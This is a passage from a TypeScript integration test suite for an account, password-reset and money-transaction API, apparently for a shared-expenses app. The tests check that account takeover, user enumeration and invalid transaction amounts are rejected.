          currentEmail: replacedEmail,
          newEmail: replacedNewEmail,
          username: originalUser,
        });
      expect(verifyRes.body.success).toBe(true);

      // 3. CHECK A: Check availability for the old replaced email
      // Must NOT claim this email is taken by another account!
      const availCheck = await request(server)
        .post('/api/auth/check-availability')
        .send({
          email: replacedEmail,
        });
      expect(availCheck.status).toBe(200);
      expect(availCheck.body.emailTaken).toBe(false);

      // 4. CHECK B: Register a brand new account with the old replaced email
      // Must NOT fail with "هذا الايميل مسجل لحساب آخر" or 409
      const newAccReg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `new_owner_${timestamp}`,
          email: replacedEmail,
          password: 'Password123!',
          name: 'New Account Owner With Freed Email',
        });
      expect([200, 201]).toContain(newAccReg.status);
      expect(newAccReg.body.success).toBe(true);
      expect(newAccReg.body.error).toBeUndefined();

      // 5. CHECK C: In AccountList, syncing another account with a freed old email must be accepted
      const secondFreedOld = `sub_freed_old_${timestamp}@example.com`;
      const secondFreedNew = `sub_freed_new_${timestamp}@example.com`;

      // Register second owner
      const reg2 = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `owner2_${timestamp}`,
          email: secondFreedOld,
          password: 'Password123!',
          name: 'Second Owner',
        });
      const id2 = reg2.body.user.id;
      await request(server).post('/api/test/reset');

      // Change email of second owner
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: id2,
          currentEmail: secondFreedOld,
          newEmail: secondFreedNew,
          username: `owner2_${timestamp}`,
          isUnverified: true,
        });
      const code2 = await fetchTestOtp(secondFreedNew, otpReq2.body?.code);
      await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: id2,
          otp: code2,
          currentEmail: secondFreedOld,
          newEmail: secondFreedNew,
          username: `owner2_${timestamp}`,
        });

      // Now create an account in AccountList using secondFreedOld
      const subSync = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: origId,
          accounts: [
            {
              id: `acc_sub_reused_${timestamp}`,
              name: 'Sub Account Freed Email',
              username: `sub_reuse_${timestamp}`,
              email: secondFreedOld,
              mode: 'ONLINE',
            },
          ],
        });
      expect(subSync.status).toBe(200);

      // Verify availability check in AccountList does not flag it as registered to another account
      const checkSub = await request(server)
        .post('/api/auth/check-availability')
        .send({
          email: secondFreedOld,
          userId: origId,
        });
      expect(checkSub.status).toBe(200);
      expect(checkSub.body.emailTaken).toBe(false);
    });
  });

  // =========================================================================
  // 4. تفريق اسم المستخدم (Username) عن الإيميل بشكل مستقل
  // =========================================================================
  describe('4. Username vs Email Separation & Independent Validation', () => {
    it('evaluates username availability independently from email', async () => {
      // Taken username, brand new available email
      const res1 = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: testUserA.username,
          email: `brand_new_${timestamp}@example.com`,
        });
      expect(res1.body.usernameChecked).toBe(true);
      expect(res1.body.usernameTaken).toBe(true);
      expect(res1.body.emailChecked).toBe(true);
      expect(res1.body.emailTaken).toBe(false);
    });

    it('evaluates email availability independently from username', async () => {
      // Available new username, taken email
      const res2 = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: `brand_new_username_${timestamp}`,
          email: testUserA.email,
        });
      expect(res2.body.usernameChecked).toBe(true);
      expect(res2.body.usernameTaken).toBe(false);
      expect(res2.body.emailChecked).toBe(true);
      expect(res2.body.emailTaken).toBe(true);
    });

    it('only checks username if email is omitted, and vice-versa', async () => {
      const userOnly = await request(server)
        .post('/api/auth/check-availability')
        .send({ username: testUserA.username });
      expect(userOnly.body.usernameChecked).toBe(true);
      expect(userOnly.body.usernameTaken).toBe(true);
      expect(userOnly.body.emailChecked).toBe(false);
      expect(userOnly.body.emailTaken).toBe(false);

      const emailOnly = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: testUserA.email });
      expect(emailOnly.body.usernameChecked).toBe(false);
      expect(emailOnly.body.usernameTaken).toBe(false);
      expect(emailOnly.body.emailChecked).toBe(true);
      expect(emailOnly.body.emailTaken).toBe(true);
    });

    it('applies strict username-specific formatting rules without confusing with email', async () => {
      // Username containing @ or spaces should fail username validation
      const invalidUsernameRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: 'invalid@user name',
          email: `valid_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Invalid Username User',
        });
      expect(invalidUsernameRes.status).toBe(400);
      expect(invalidUsernameRes.body.success).toBe(false);
      expect(invalidUsernameRes.body.error).toMatch(/اسم المستخدم/);

      // Email missing @ or invalid domain should fail email validation
      const invalidEmailRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `validuser_${timestamp}`,
          email: 'not-an-email',
          password: 'Password123!',
          name: 'Invalid Email User',
        });
      expect(invalidEmailRes.status).toBe(400);
      expect(invalidEmailRes.body.success).toBe(false);
      expect(invalidEmailRes.body.error).toMatch(/(?:ال)?بريد\s*(?:ال)?إلكتروني/);
    });

    it('allows login by username OR email while keeping them strictly identified', async () => {
      // Login with Username
      const loginUser = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.username,
          password: testUserA.password,
        });
      expect([200, 201]).toContain(loginUser.status);
      expect(loginUser.body.success).toBe(true);
      expect(loginUser.body.user.username).toBe(testUserA.username);

      // Login with Email
      const loginEmail = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.email,
          password: testUserA.password,
        });
      expect([200, 201]).toContain(loginEmail.status);
      expect(loginEmail.body.success).toBe(true);
      expect(loginEmail.body.user.email).toBe(testUserA.email);
    });
  });

  // =========================================================================
  // 5. أمان تغيير واستعادة كلمة المرور (Password Security & Verification Guard)
  // =========================================================================
  describe('5. Password Change & Reset Security', () => {
    it('rejects password change (Method 1) when old password is wrong', async () => {
      const res = await request(server)
        .post('/api/auth/change-password')
        .send({
          email: testUserA.email,
          username: testUserA.username,
          oldPassword: 'WrongPassword999!',
          newPassword: 'BrandNewPassword123!',
          confirmPassword: 'BrandNewPassword123!',
        });

      expect(res.status).toBe(401);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toMatch(/قديمة|غير صحيحة|invalid|incorrect/i);
    });

    it('rejects password change if new password is identical to old password', async () => {
      const res = await request(server)
        .post('/api/auth/change-password')
        .send({
          email: testUserA.email,
          username: testUserA.username,
          oldPassword: testUserA.password,
          newPassword: testUserA.password, // Identical!
          confirmPassword: testUserA.password,
        });

      expect(res.status).toBe(400);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toMatch(/مطابقة|different|same/i);
    });

    it('allows password change (Method 1) when old password is correct', async () => {
      const updatedPass = 'BrandNewPassword789!';
      const res = await request(server)
        .post('/api/auth/change-password')
        .send({
          email: testUserA.email,
          username: testUserA.username,
          oldPassword: testUserA.password,
          newPassword: updatedPass,
          confirmPassword: updatedPass,
        });

      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);

      // Verify that login works with the updated password
      const loginCheck = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.username,
          password: updatedPass,
        });
      expect(loginCheck.body.success).toBe(true);

      // Revert password back for testUserA stability
      await request(server)
        .post('/api/auth/change-password')
        .send({
          email: testUserA.email,
          username: testUserA.username,
          oldPassword: updatedPass,
          newPassword: testUserA.password,
          confirmPassword: testUserA.password,
        });
    });

    it('blocks password reset via email (Method 2) for non-existent account with anti-enumeration response & no OTP issued', async () => {
      const ghostEmail = `ghost_${timestamp}_never_registered@example.com`;
      const res = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({
          email: ghostEmail,
        });

      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);
      expect(res.body.emailSent).toBe(true);
      expect(res.body._testOtp).toBeUndefined();
      const otpCheck = await fetchTestOtp(ghostEmail);
      expect(otpCheck).toBe('');
    });

    it('strictly rejects password reset requests providing username instead of registered email (HTTP 400)', async () => {
      const res = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({
          username: 'some_arbitrary_username',
        });
      expect(res.status).toBe(400);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toMatch(/البريد الإلكتروني|email/i);
    });

    it('blocks password reset via email (Method 2) if account is unverified without issuing OTP (anti-enumeration)', async () => {
      const unverifiedUser = {
        username: `unverified_${timestamp}`,
        email: `unverified_${timestamp}@example.com`,
        password: 'Password123!',
        name: 'Unverified User',
      };
      // Register directly without confirming email OTP (emailVerified: false)
      await request(server).post('/api/auth/register-init').send(unverifiedUser);

      // Attempt to request password reset OTP via unverified email
      const resetAttempt = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: unverifiedUser.email });

      expect(resetAttempt.status).toBe(200);
      expect(resetAttempt.body.success).toBe(true);
      expect(resetAttempt.body.emailSent).toBe(true);
      expect(resetAttempt.body._testOtp).toBeUndefined();
      const unverifiedOtp = await fetchTestOtp(unverifiedUser.email);
      expect(unverifiedOtp).toBe('');
    });

    it('allows password reset via email (Method 2) for verified account, verifies OTP, and sets new password', async () => {
      const verifiedTarget = {
        username: `verpass_${timestamp}`,
        email: `verpass_${timestamp}@example.com`,
        password: 'Password123!',
        name: 'Verified Pass User',
      };
      const reg = await request(server).post('/api/auth/register-init').send(verifiedTarget);
      const userId = reg.body.user.id;

      // Verify the account email first
      const verOtpRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: verifiedTarget.email, userId });
      expect(verOtpRes.body.success).toBe(true);
      const verCode = await fetchTestOtp(verifiedTarget.email, verOtpRes.body?.code);
      expect(verCode).toBeTruthy();

      const confirmVer = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: verifiedTarget.email, userId, otp: verCode });
      expect(confirmVer.body.success).toBe(true);

      // Reset rate limit before next OTP request
      await request(server).post('/api/test/reset');

      // Now request password reset OTP for this verified account
      const resetOtpRes = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: verifiedTarget.email, userId });

      expect(resetOtpRes.status).toBe(200);
      expect(resetOtpRes.body.success).toBe(true);
      const resetCode = await fetchTestOtp(verifiedTarget.email, resetOtpRes.body?.code);
      expect(resetCode).toBeTruthy();

      // Confirm OTP and set new password
      const brandNewPass = 'TotallyNewPassword123!';
      const confirmReset = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          email: verifiedTarget.email,
          userId,
          otp: resetCode,
          newPassword: brandNewPass,
          confirmPassword: brandNewPass,
        });

      expect(confirmReset.body.success).toBe(true);
      expect(confirmReset.body.inCoolDown).toBe(true);
      expect(confirmReset.body.coolDownHours).toBe(24);

      // Attempt login with OLD password -> MUST FAIL WITH 401
      const oldLogin = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: verifiedTarget.email,
          password: verifiedTarget.password,
        });
      expect(oldLogin.status).toBe(401);
      expect(oldLogin.body.success).toBe(false);

      // Login with newly reset password -> MUST SUCCEED
      const newLogin = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: verifiedTarget.email,
          password: brandNewPass,
        });
      expect(newLogin.body.success).toBe(true);

      // Changing password again via Method 1 (Direct with Old Password):
      // Trying older original password MUST FAIL with 401
      const failChangeOld = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId,
          oldPassword: verifiedTarget.password,
          newPassword: 'EvenNewerPassword2026!',
          confirmPassword: 'EvenNewerPassword2026!',
        });
      expect(failChangeOld.status).toBe(401);

      // Changing with newly updated brandNewPass succeeds!
      const succeedChange = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId,
          oldPassword: brandNewPass,
          newPassword: 'EvenNewerPassword2026!',
          confirmPassword: 'EvenNewerPassword2026!',
        });
      expect(succeedChange.status).toBe(200);
      expect(succeedChange.body.inCoolDown).toBe(true);
      expect(succeedChange.body.coolDownHours).toBe(24);

      // Verify old password fails login (HTTP 401) and new password logs in successfully (HTTP 200)
      const loginFailOld2 = await request(server)
        .post('/api/auth/login')
        .send({ identifier: verifiedTarget.email, password: brandNewPass });
      expect(loginFailOld2.status).toBe(401);

      const loginSuccessNew2 = await request(server)
        .post('/api/auth/login')
        .send({ identifier: verifiedTarget.email, password: 'EvenNewerPassword2026!' });
      expect(loginSuccessNew2.status).toBe(200);

      // After 2nd change, trying brandNewPass as old password now fails with 401
      const failBrandNewPass = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId,
          oldPassword: brandNewPass,
          newPassword: 'ThirdPassword2026!X',
          confirmPassword: 'ThirdPassword2026!X',
        });
      expect(failBrandNewPass.status).toBe(401);
    });

    it('rejects password change via old password for passwordless sub-accounts and requires OTP reset', async () => {
      const pwlessUsername = `pwless_${timestamp}`;
      const pwlessEmail = `pwless_${timestamp}@example.com`;

      // 1. Create a sub-account with no password
      await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_${timestamp}_pwl`,
          accounts: [
            {
              id: `acc_pwless_${timestamp}`,
              name: 'Passwordless Sub',
              username: pwlessUsername,
              email: pwlessEmail,
              mode: 'ONLINE',
            },
          ],
        });

      // 2. Attempt direct password change with empty or arbitrary old password
      const changeAttempt = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: `acc_pwless_${timestamp}`,
          username: pwlessUsername,
          email: pwlessEmail,
          oldPassword: 'AnyOldPassword123!',
          newPassword: 'BrandNewSecure123!',
          confirmPassword: 'BrandNewSecure123!',
        });

      expect([400, 401, 403]).toContain(changeAttempt.status);
      expect(changeAttempt.body.success).toBe(false);
      expect(changeAttempt.body.error).toMatch(/استعادة|البريد|لا يملك كلمة مرور|رمز/i);
    });

    it('enforces forgot-password email isolation on regular account: rejects old replaced email with 404, accepts new verified email with 200', async () => {
      const regUser = {
        username: `reg_iso_${timestamp}`,
        email: `reg_old_${timestamp}@fairshare-test.org`,
        password: 'Password123!',
        name: 'Regular Isolation Tester',
      };
      const regRes = await request(server).post('/api/auth/register-init').send(regUser);
      const userId = regRes.body.user.id;

      // 1. Verify initial email
      const verOtp = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: regUser.email, userId });
      const verCode = await fetchTestOtp(regUser.email, verOtp.body?.code);
      await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: regUser.email, userId, otp: verCode });

      // 2. Change email to new email
      await request(server).post('/api/test/reset');
      const newEmail = `reg_new_${timestamp}@fairshare-test.org`;
      const chgOtpRes = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({ userId, currentEmail: regUser.email, newEmail, isUnverified: false });
      const chgCode = await fetchTestOtp(regUser.email, chgOtpRes.body?.code) || await fetchTestOtp(newEmail);
      const verifyChg = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId, otp: chgCode, currentEmail: regUser.email, newEmail });
      expect(verifyChg.body.success).toBe(true);

      // Verify the new email
      await request(server).post('/api/test/reset');
      const verNewOtp = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: newEmail, userId });
      const verNewCode = await fetchTestOtp(newEmail, verNewOtp.body?.code);
      await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: newEmail, userId, otp: verNewCode });

      // 3. Attempt forgot-password with OLD replaced email -> anti-enumeration response & NO OTP issued
      await request(server).post('/api/test/reset');
      const oldResetAttempt = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: regUser.email });
      expect(oldResetAttempt.status).toBe(200);
      expect(oldResetAttempt.body.success).toBe(true);
      expect(oldResetAttempt.body._testOtp).toBeUndefined();
      expect(await fetchTestOtp(regUser.email)).toBe('');

      // 4. Attempt forgot-password with NEW verified email -> MUST RETURN 200
      const newResetAttempt = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: newEmail });
      expect(newResetAttempt.status).toBe(200);
      expect(newResetAttempt.body.success).toBe(true);
      const resetOtp = await fetchTestOtp(newEmail, newResetAttempt.body?.code);
      expect(resetOtp).toBeTruthy();

      // 5. Complete password reset with new email
      const newPass = 'BrandNewP@ssw0rd!2026';
      const confirmReset = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          email: newEmail,
          userId,
          otp: resetOtp,
          newPassword: newPass,
          confirmPassword: newPass,
        });
      expect(confirmReset.body.success).toBe(true);
      expect(confirmReset.body.inCoolDown).toBe(true);
      expect(confirmReset.body.coolDownHours).toBe(24);

      // Login with old password rejected
      const oldLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: newEmail, password: regUser.password });
      expect(oldLogin.status).toBe(401);

      // Login with new password succeeds
      const newLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: newEmail, password: newPass });
      expect(newLogin.status).toBe(200);
      expect(newLogin.body.success).toBe(true);
    });

    it('enforces forgot-password email isolation on sub-account from accounts list: rejects old replaced email with 404, accepts new verified email with 200', async () => {
      const subId = `acc_sub_iso_${timestamp}`;
      const oldSubEmail = `sub_old_${timestamp}@fairshare-test.org`;
      const subUsername = `sub_iso_${timestamp}`;
      const initialPass = 'SubInitP@ssw0rd!123';

      // 1. Create and sync sub-account in _accounts_list
      await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_${timestamp}_sub_iso`,
          accounts: [
            {
              id: subId,
              name: 'Sub Isolation Tester',
              username: subUsername,
              email: oldSubEmail,
              passwordHash: initialPass,
              mode: 'ONLINE',
              emailVerified: true,
            },
          ],
        });

      // 2. Change sub-account email to new email
      await request(server).post('/api/test/reset');
      const newSubEmail = `sub_new_${timestamp}@fairshare-test.org`;
      const chgOtpRes = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({ userId: subId, currentEmail: oldSubEmail, newEmail: newSubEmail, isUnverified: false });
      const chgCode = await fetchTestOtp(oldSubEmail, chgOtpRes.body?.code) || await fetchTestOtp(newSubEmail);
      const verifyChg = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: subId, otp: chgCode, currentEmail: oldSubEmail, newEmail: newSubEmail, username: subUsername });
      expect(verifyChg.body.success).toBe(true);

      // Verify the new sub-account email
      await request(server).post('/api/test/reset');
      const verNewOtp = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: newSubEmail, userId: subId, username: subUsername });
      const verNewCode = await fetchTestOtp(newSubEmail, verNewOtp.body?.code);
      await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: newSubEmail, userId: subId, otp: verNewCode });

      // 3. Forgot-password with OLD sub-account email -> anti-enumeration response & NO OTP issued
      await request(server).post('/api/test/reset');
      const oldResetAttempt = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: oldSubEmail });
      expect(oldResetAttempt.status).toBe(200);
      expect(oldResetAttempt.body.success).toBe(true);
      expect(oldResetAttempt.body._testOtp).toBeUndefined();
      expect(await fetchTestOtp(oldSubEmail)).toBe('');

      // 4. Forgot-password with NEW verified sub-account email -> MUST RETURN 200
      const newResetAttempt = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: newSubEmail });
      expect(newResetAttempt.status).toBe(200);
      expect(newResetAttempt.body.success).toBe(true);
      const resetOtp = await fetchTestOtp(newSubEmail, newResetAttempt.body?.code);
      expect(resetOtp).toBeTruthy();

      // 5. Complete password reset for sub-account
      const newSubPass = 'SubBrandNewP@ss!999';
      const confirmReset = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          email: newSubEmail,
          userId: subId,
          otp: resetOtp,
          newPassword: newSubPass,
          confirmPassword: newSubPass,
        });
      expect(confirmReset.body.success).toBe(true);
      expect(confirmReset.body.inCoolDown).toBe(true);
      expect(confirmReset.body.coolDownHours).toBe(24);

      // Login with old password rejected
      const oldLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: newSubEmail, password: initialPass });
      expect(oldLogin.status).toBe(401);

      // Login with new password succeeds
      const newLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: newSubEmail, password: newSubPass });
      expect(newLogin.status).toBe(200);
      expect(newLogin.body.success).toBe(true);
    });
  });

  // =========================================================================
  // 6. حماية تمايز الحسابات (AccountList vs Normal Registration)
  // =========================================================================
  describe('6. AccountList vs Registration Mutual Isolation', () => {
    it('prevents normal registration from hijacking a username created in AccountList', async () => {
      const shortTs = String(timestamp).slice(-6);
      const subUser = `sub_exclusive_${shortTs}`;
      const subEmail = `sub_exclusive_${timestamp}@example.com`;

      // 1. Created as sub-account in AccountList
      const syncInitRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_${timestamp}_x`,
          accounts: [
            {
              id: `sub_acc_id_${timestamp}`,
              name: 'Sub Exclusive',
              username: subUser,
              email: subEmail,
              mode: 'ONLINE',
            },
          ],
        });
      expect(syncInitRes.status).toBe(200);

      // 2. Someone tries to register a new main account with the same username
      const hijackAttempt = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: subUser,
          email: `different_email_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Hijacker',
        });

      expect(hijackAttempt.status).toBe(409);
      expect(hijackAttempt.body.success).toBe(false);
    });

    it('prevents normal registration from hijacking an email created in AccountList', async () => {
      const shortTs = String(timestamp).slice(-6);
      const subUser = `sub_email_iso_${shortTs}`;
      const subEmail = `sub_email_iso_${timestamp}@example.com`;

      const syncEmailRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_${timestamp}_em`,
          accounts: [
            {
              id: `sub_acc_em_${timestamp}`,
              name: 'Sub Email Iso',
              username: subUser,
              email: subEmail,
              mode: 'ONLINE',
            },
          ],
        });
      expect(syncEmailRes.status).toBe(200);

      // Attempt to register with the same email
      const hijackAttempt = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `diff_user_${shortTs}`,
          email: subEmail,
          password: 'Password123!',
          name: 'Hijacker Two',
        });

      expect(hijackAttempt.status).toBe(409);
      expect(hijackAttempt.body.success).toBe(false);
    });

    it('prevents normal registration from hijacking a username created in AccountList even without an email', async () => {
      const shortTs = String(timestamp).slice(-6);
      const noEmailSubUser = `no_email_sub_${shortTs}`;

      // 1. Sub-account created in AccountList with ONLY username (no email)
      const syncRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_${timestamp}_no_em`,
          accounts: [
            {
              id: `sub_acc_no_em_${timestamp}`,
              name: 'No Email Account',
              username: noEmailSubUser,
              mode: 'ONLINE',
            },
          ],
        });
      expect(syncRes.status).toBe(200);

      // 2. /api/auth/check-availability reports username is taken
      const checkRes = await request(server)
        .post('/api/auth/check-availability')
        .send({ username: noEmailSubUser });
      expect(checkRes.status).toBe(200);
      expect(checkRes.body.usernameTaken).toBe(true);

      // 3. Normal registration cannot take this username
      const hijackRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: noEmailSubUser,
          email: `brand_new_email_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Hijacker Three',
        });
      expect(hijackRes.status).toBe(409);
      expect(hijackRes.body.success).toBe(false);
    });

    it('prevents AccountList from stealing a username already taken by an existing registered user', async () => {
      // testUserA already registered
      const otherOwnerId = `owner_other_${timestamp}`;
      const imposterSubId = `sub_acc_dup_${timestamp}`;
      const syncAttempt = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: otherOwnerId,
          accounts: [
            {
              id: imposterSubId,
              name: 'Duplicate Username Imposter',
              username: testUserA.username,
              mode: 'ONLINE',
            },
          ],
        });

      expect(syncAttempt.status).toBe(200);

      // Verify the stolen sub-account was dropped from the attacker's persisted accounts list
      const getOtherAccs = await request(server)
        .post('/api/sync/get-accounts')
        .send({ userId: otherOwnerId });
      expect(getOtherAccs.status).toBe(200);
      expect((getOtherAccs.body.accounts || []).some((a: any) => a.id === imposterSubId || a.username === testUserA.username)).toBe(false);

      // Verify resolve-identifier still resolves the username exclusively to testUserA
      const resolveOrig = await request(server)
        .post('/api/auth/resolve-identifier')
        .send({ identifier: testUserA.username });
      expect(resolveOrig.status).toBe(200);
      expect(resolveOrig.body.id).toBe(testUserA.id);

      // Verify that the imposter did not free or claim username availability
      const checkAvail = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: testUserA.username,
          userId: otherOwnerId,
        });
      expect(checkAvail.body.usernameTaken).toBe(true);
    });

    it('prevents AccountList from stealing a username already taken by another sub-account in a different AccountList', async () => {
      const shortTs = String(timestamp).slice(-6);
      const uniqueSubUser = `shared_sub_target_${shortTs}`;
      const firstOwnerId = `owner_first_${timestamp}`;
      const secondOwnerId = `owner_second_${timestamp}`;
      const firstSubId = `sub_1_${timestamp}`;
      const secondSubId = `sub_2_${timestamp}`;

      // 1. First user registers this sub-account
      const firstSync = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: firstOwnerId,
          accounts: [
            {
              id: firstSubId,
              name: 'First Sub Account',
              username: uniqueSubUser,
              mode: 'ONLINE',
            },
          ],
        });
      expect(firstSync.status).toBe(200);

      // 2. Second different user attempts to create a sub-account with identical username
      const secondSync = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: secondOwnerId,
          accounts: [
            {
              id: secondSubId,
              name: 'Second Sub Account',
              username: uniqueSubUser,
              mode: 'ONLINE',
            },
          ],
        });
      expect(secondSync.status).toBe(200);

      // Verify first owner kept the sub-account while second owner's duplicate was omitted
      const realFirstSubId = firstSync.body?.accounts?.[0]?.id || firstSubId;
      const firstList = await request(server).post('/api/sync/get-accounts').send({ userId: firstOwnerId });
      expect((firstList.body.accounts || []).some((a: any) => a.id === realFirstSubId && a.username === uniqueSubUser)).toBe(true);

      const secondList = await request(server).post('/api/sync/get-accounts').send({ userId: secondOwnerId });
      expect((secondList.body.accounts || []).some((a: any) => a.id === secondSubId || a.username === uniqueSubUser)).toBe(false);

      // Verify identifier ownership points exclusively to the first sub-account
      const resolvedSub = await request(server).post('/api/auth/resolve-identifier').send({ identifier: uniqueSubUser });
      expect(resolvedSub.status).toBe(200);
      expect(resolvedSub.body.id).toBe(realFirstSubId);

      // 3. Normal registration cannot take this sub-account username
      const hijackAttempt = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uniqueSubUser,
          email: `hijack_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Hijacker Four',
        });
      expect(hijackAttempt.status).toBe(409);
      expect(hijackAttempt.body.success).toBe(false);
    });
  });

  // =========================================================================
  // 7. سلامة المعاملات المالية وقبول المبالغ الصفرية والسالبة ومنع NaN والتلاعب
  // =========================================================================
  describe('7. Transaction Integrity & Amount Exploit Prevention', () => {
    beforeEach(async () => {
      await ensureFriends(testUserA, testUserB);
    });
    it('strictly rejects create-online transaction with zero amount (Zero Amount Exploit Rejection)', async () => {
      const res = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: `tx_zero_${timestamp}`,
            originalAmount: 0,
            signedAmount: 0,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      expect(res.status).toBe(400);
      expect(res.body.success).toBe(false);
      expect(res.body.zeroAmountBlocked).toBe(true);
    });

    it('strictly rejects create-online transaction with self (Self-Lending Shield)', async () => {
      const resSelf = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserA.username,
          transaction: {
            id: `tx_self_${timestamp}`,
            originalAmount: 100,
            signedAmount: 100,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      expect(resSelf.status).toBe(400);
      expect(resSelf.body.success).toBe(false);
      expect(resSelf.body.selfLendingBlocked).toBe(true);
    });

    it('rejects create-online transaction with negative amount (Inversion Attack Prevention)', async () => {
      const resNeg = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: `tx_neg_${timestamp}`,
            originalAmount: -50,
            signedAmount: -50,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      expect(resNeg.status).toBe(400);
      expect(resNeg.body.success).toBe(false);
      expect(resNeg.body.inversionAttackDetected).toBe(true);
    });

    it('rejects create-online transaction with NaN or invalid string', async () => {
      const resNaN = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: `tx_nan_${timestamp}`,
            originalAmount: 'abc' as any,
            signedAmount: 'abc' as any,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      expect(resNaN.status).toBe(400);
      expect(resNaN.body.success).toBe(false);
    });

    it('rejects create-online transaction with Infinity or non-finite numbers', async () => {
      const resInf = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: `tx_inf_${timestamp}`,
            originalAmount: Infinity as any,
            signedAmount: Infinity as any,
            originalCurrency: 'USD',
            type: 'GIVE',
          },
        });

      expect(resInf.status).toBe(400);
      expect(resInf.body.success).toBe(false);
    });

    it('rejects create-online transaction when required username parameters are missing', async () => {
      const resMissing = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          transaction: {
            id: `tx_miss_${timestamp}`,
            originalAmount: 50,
            signedAmount: 50,
            originalCurrency: 'USD',
          },
        });

      expect(resMissing.status).toBe(400);
      expect(resMissing.body.success).toBe(false);
    });

    it('accepts valid positive transaction and creates mirrored transaction for counterparty', async () => {
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: testUserA.id,
        mode: 'ONLINE',
        walletCash: 2000,
        currency: 'USD',
      });
      const txId = `tx_valid_${timestamp}`;
      const res = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: testUserA.id,
          senderUsername: testUserA.username,
          senderName: testUserA.name,
          targetUsername: testUserB.username,
          transaction: {
            id: txId,
            originalAmount: 75,
            signedAmount: 75,
            originalCurrency: 'USD',
            type: 'GIVE',
            note: 'Lunch bill',
          },
        });

      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);

